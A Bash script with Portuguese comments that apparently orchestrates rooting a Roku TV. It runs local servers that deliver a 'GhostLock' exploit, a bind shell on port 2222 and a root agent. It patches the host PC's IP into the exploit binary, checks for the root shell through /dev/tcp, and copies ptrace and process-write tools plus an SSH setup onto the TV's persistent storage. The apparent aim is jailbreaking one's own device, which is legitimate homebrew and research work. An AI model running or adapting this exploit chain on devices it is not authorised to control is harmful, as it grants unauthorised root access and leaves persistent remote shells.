#!/usr/bin/env bash
# start_servers.sh - sobe (ou conserta) os servidores do root da TV.
#
#   bash start_servers.sh          # sobe o que falta, mantem o que esta certo
#   bash start_servers.sh --force  # reinicia tudo (inclusive auto_root)
#
# Servidores:
#   47127  agent8.rld      (agente uid=500 carregado pela pagina Ginga)
#   47190  gx_bind.rld     (exploit GhostLock + bindsh 2222)
#   47192  rootagent7      (agente root com bindsh, ELF cru)
#   47193  miragemd.arm    (servidor local do gerenciador, porta 8090)
#   47140  auto_root.py    (dispara o exploit quando o agente conecta)
set -u

DIR="${ROKU_STATE_DIR:-/tmp/opencode}"
HERE="$(cd "$(dirname "$0")" && pwd)"
TV="${ROKU_HOST:-192.168.1.100}"
export ROKU_HOST="$TV"
TARGET="${ROKU_TARGET:-}"
REPO="${MIRAGEM_REPO:-$(cd "$(dirname "$0")/.." 2>/dev/null && pwd)}"
PAY="$REPO/payload/$TARGET"
PC_IP="${ROKU_PC_IP:-}"
FORCE=0
BOOTSTRAP=0
for _a in "$@"; do
    case "$_a" in
        --force|-f) FORCE=1 ;;
        --bootstrap) BOOTSTRAP=1 ;;
    esac
done
case "${MIRAGEM_BOOTSTRAP:-0}" in 1|true|yes|on) BOOTSTRAP=1;; esac
PLUGIN_POC="${MIRAGEM_PLUGIN_POC:-/home/teogabriel/roku-2/roku/analysis/plugin-poc}"
NATIVE_POC="${MIRAGEM_NATIVE_POC:-/home/teogabriel/roku-2/roku/analysis/native-poc}"

mkdir -p "$DIR" 2>/dev/null
cd "$DIR" 2>/dev/null || { echo "start_servers: diretorio $DIR nao existe"; exit 1; }

log() { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }

port_pid() {  # $1 = porta
    ss -lntp 2>/dev/null | awk -v p=":$1" '$4 ~ (p "$")' \
        | sed -n 's/.*pid=\([0-9]*\).*/\1/p' | head -1
}

pick() {  # $1 = nome no payload/<target>/, $2 = fallback no DIR
    if [ -n "$TARGET" ] && [ -f "$PAY/$1" ]; then printf '%s' "$PAY/$1"; else printf '%s' "$DIR/$2"; fi
}

# gx_bind.rld e compilado com HOST_IP. O payload publicado usa o placeholder
# 255.255.255.255 e recebe o IP do PC aqui (mesmo tamanho, so a string muda).
patch_ip() {  # $1 = origem, $2 = destino, $3 = ip
    python3 - "$1" "$2" "$3" <<'PY'
import sys
src, dst, ip = sys.argv[1], sys.argv[2], sys.argv[3]
d = open(src, 'rb').read()
ph = b'255.255.255.255'
if ph not in d:
    open(dst, 'wb').write(d)
    sys.exit(0)
open(dst, 'wb').write(d.replace(ph, ip.encode('ascii') + b'\x00' * (len(ph) - len(ip))))
PY
}

root_up() {  # root na TV (SSH 22 ou shell legado 2222)?
    timeout 2 bash -c "echo > /dev/tcp/$TV/2222" 2>/dev/null && return 0
    timeout 2 bash -c "echo > /dev/tcp/$TV/22" 2>/dev/null
}

serve() {  # $1 = porta, $2 = arquivo
    local port="$1" file="$2" pid cmd
    if [ ! -f "$file" ]; then
        log "ERRO: $file nao existe em $DIR"
        return 1
    fi
    pid="$(port_pid "$port")"
    if [ -n "$pid" ] && [ "$FORCE" = 0 ]; then
        cmd="$(tr '\0' ' ' <"/proc/$pid/cmdline" 2>/dev/null)"
        case "$cmd" in
            *"$file"*) log "porta $port OK  ($file, pid $pid)"; return 0 ;;
        esac
        log "porta $port com arquivo errado (pid $pid: ${cmd% }) -> reiniciando"
    elif [ -n "$pid" ]; then
        log "porta $port: reiniciando a pedido (--force)"
    fi
    [ -n "${pid:-}" ] && { kill "$pid" 2>/dev/null; sleep 0.7; }
    nohup python3 -u srvrld_multi.py "$port" "$file" >"srv_$port.log" 2>&1 &
    sleep 0.6
    pid="$(port_pid "$port")"
    if [ -n "$pid" ]; then
        log "porta $port -> $file (pid $pid)"
    else
        log "ERRO: porta $port nao subiu (veja $DIR/srv_$port.log)"
        return 1
    fi
}

start_auto() {
    local pid cmd
    pid="$(port_pid 47140)"
    if [ -n "$pid" ] && [ "$FORCE" = 0 ]; then
        cmd="$(tr '\0' ' ' <"/proc/$pid/cmdline" 2>/dev/null)"
        case "$cmd" in
            *auto_root.py*)
                # processo certo, mas o flag interno "ran" pode estar travado
                log "auto_root reiniciando para zerar o flag (pid $pid)"
                kill "$pid" 2>/dev/null
                sleep 0.7
                ;;
            *)
                log "porta 47140 ocupada por outro processo (pid $pid) -> reiniciando"
                kill "$pid" 2>/dev/null
                sleep 0.7
                ;;
        esac
    elif [ -n "$pid" ]; then
        kill "$pid" 2>/dev/null
        sleep 0.7
    fi
    rm -f root_shell_up
    nohup python3 -u auto_root.py >auto_root.log 2>&1 &
    sleep 0.7
    pid="$(port_pid 47140)"
    if [ -n "$pid" ]; then
        log "porta 47140 -> auto_root.py (pid $pid)"
    else
        log "ERRO: auto_root nao subiu (veja $DIR/auto_root.log)"
        return 1
    fi
}

sync_apps_min() {  # prepara /tmp/miragem + apps.sh/bootstrap/store na TV (root)
    local _port_pid _f _n _base
    root_up || return 0
    python3 "$HERE/tvcmd.py" "mkdir -p /tmp/miragem /tmp/miragem/store/packages /tmp/miragem/apps /tmp/miragem/bin /tmp/miragem/ssh/bin /tmp/miragem/ssh/home /nvram/miragem /nvram/miragem/ssh /nvram/miragem/apps/packages /nvram/miragem/apps/backups /nvram/miragem/store/packages /nvram/miragem/bin" >/dev/null 2>&1 || return 0
    # tvput/tvcmd usam SSH 22 quando ativo; senao o fallback legado sobe o 2323 sozinho
    [ -f "$HERE/apps.sh" ] && python3 "$HERE/tvput.py" /tmp/miragem/apps.sh "$HERE/apps.sh" >/dev/null 2>&1 && \
        python3 "$HERE/tvcmd.py" "cp -f /tmp/miragem/apps.sh /nvram/miragem/apps.sh; chmod 755 /tmp/miragem/apps.sh /nvram/miragem/apps.sh" >/dev/null 2>&1 || true
    [ -f "$HERE/miragem_bootstrap.sh" ] && python3 "$HERE/tvput.py" /tmp/miragem/miragem_bootstrap.sh "$HERE/miragem_bootstrap.sh" >/dev/null 2>&1 && \
        python3 "$HERE/tvcmd.py" "cp -f /tmp/miragem/miragem_bootstrap.sh /nvram/miragem/miragem_bootstrap.sh; chmod 755 /tmp/miragem/miragem_bootstrap.sh /nvram/miragem/miragem_bootstrap.sh" >/dev/null 2>&1 || true
    if [ -f "$REPO/store/index.json" ]; then
        python3 "$HERE/tvput.py" /tmp/miragem/store/index.json "$REPO/store/index.json" >/dev/null 2>&1 && \
            python3 "$HERE/tvcmd.py" "cp -f /tmp/miragem/store/index.json /nvram/miragem/store/index.json; chmod 644 /tmp/miragem/store/index.json /nvram/miragem/store/index.json" >/dev/null 2>&1 || true
    fi
    for _n in patchtool pluglist attrdump; do
        [ -f "$PLUGIN_POC/$_n" ] || continue
        python3 "$HERE/tvput.py" "/tmp/miragem/bin/$_n" "$PLUGIN_POC/$_n" >/dev/null 2>&1 && \
            python3 "$HERE/tvcmd.py" "cp -f /tmp/miragem/bin/$_n /nvram/miragem/bin/$_n; chmod 755 /nvram/miragem/bin/$_n" >/dev/null 2>&1 || true
    done
    for _n in procwrite ptraceput; do
        [ -f "$NATIVE_POC/tools/$_n" ] || continue
        python3 "$HERE/tvput.py" "/tmp/miragem/bin/$_n" "$NATIVE_POC/tools/$_n" >/dev/null 2>&1 && \
            python3 "$HERE/tvcmd.py" "cp -f /tmp/miragem/bin/$_n /nvram/miragem/bin/$_n; chmod 755 /nvram/miragem/bin/$_n" >/dev/null 2>&1 || true
    done
    [ -f "$HERE/ssh_setup.sh" ] && ROKU_HOST="$TV" bash "$HERE/ssh_setup.sh" --ensure >/dev/null 2>&1 || true
    return 0
}

echo "=== Roku root: servidores ($DIR) ==="
if [ -n "$TARGET" ]; then
    echo "alvo: $TARGET ($PAY)"
    [ -d "$PAY" ] || echo "AVISO: $PAY nao existe; usando os arquivos de $DIR"
fi
if [ -z "$PC_IP" ]; then
    PC_IP="$(ip route get "$TV" 2>/dev/null | sed -n 's/.* src \([0-9.]*\).*/\1/p' | head -1)"
fi
GB="$(pick gx_bind.rld gx_bind.rld)"
if [ -n "$PC_IP" ] && [ -f "$GB" ]; then
    patch_ip "$GB" "$DIR/gx_bind.served.rld" "$PC_IP" && GB="$DIR/gx_bind.served.rld"
    echo "gx_bind: IP do PC = $PC_IP"
elif [ -f "$GB" ]; then
    echo "AVISO: IP do PC nao detectado; use ROKU_PC_IP=192.168.1.2"
fi
serve 47127 "$(pick agent8.rld agent8.rld)"
serve 47190 "$GB"
serve 47192 "$(pick rootagent7 rootagent7)"
MG="$(pick miragemd.arm miragem_new/miragemd.arm)"
[ -f "$MG" ] || MG="$REPO/tools/miragemd.arm"
serve 47193 "$MG"
if [ "$FORCE" = 1 ]; then
    start_auto
elif root_up; then
    log "root ja ativo na TV ($TV: SSH 22 ou legado 2222) - auto_root nao precisa rodar"
else
    log "root fechado (SSH 22/legado 2222) - preparando o auto_root para o proximo OK na TV"
    start_auto
fi

echo
if root_up; then
    echo "PRONTO: root ativo em $TV (SSH 22 com Dropbear/tvsh; shell legado 2222 como fallback)."
    sync_apps_min
    if [ "$BOOTSTRAP" = "1" ]; then
        if [ -f "$REPO/tools/miragem_bootstrap.sh" ]; then
            echo "== bootstrap (superroot + manager + apps)"
            ROKU_HOST="$TV" ROKU_TARGET="$TARGET" MIRAGEM_REPO="$REPO" \
                bash "$REPO/tools/miragem_bootstrap.sh" || echo "aviso: bootstrap retornou $?"
        else
            echo "aviso: tools/miragem_bootstrap.sh ausente"
        fi
    fi
else
    echo "PRONTO: servidores no ar. Na TV: abra a pagina GINGA LAB (Antena TV)"
    echo "        e aperte OK no controle; em ~20-30 s o root sobe (SSH 22 + fallback 2222)."
    if [ "$BOOTSTRAP" = "1" ]; then
        echo "        O auto_root.py chamara o bootstrap automaticamente quando o root subir."
    fi
fi
